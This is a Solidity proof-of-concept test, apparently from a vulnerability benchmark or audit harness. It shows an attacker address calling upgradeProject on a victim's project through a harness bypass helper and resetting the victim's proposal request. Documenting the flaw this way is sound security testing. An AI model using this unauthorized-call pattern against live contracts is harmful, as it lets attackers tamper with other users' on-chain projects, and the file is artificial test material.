// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_490_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        bytes32 pid = keccak256("victim-live-project");

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 beforeReq,) = blueprint.getProjectInfo(pid);
        assertTrue(beforeReq != bytes32(0), "proposal request not set");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "unauthorized upgradeProject bypass failed");

        (, bytes32 afterReq,) = blueprint.getProjectInfo(pid);
        assertEq(afterReq, bytes32(0), "proposal request was not reset");
    }
}
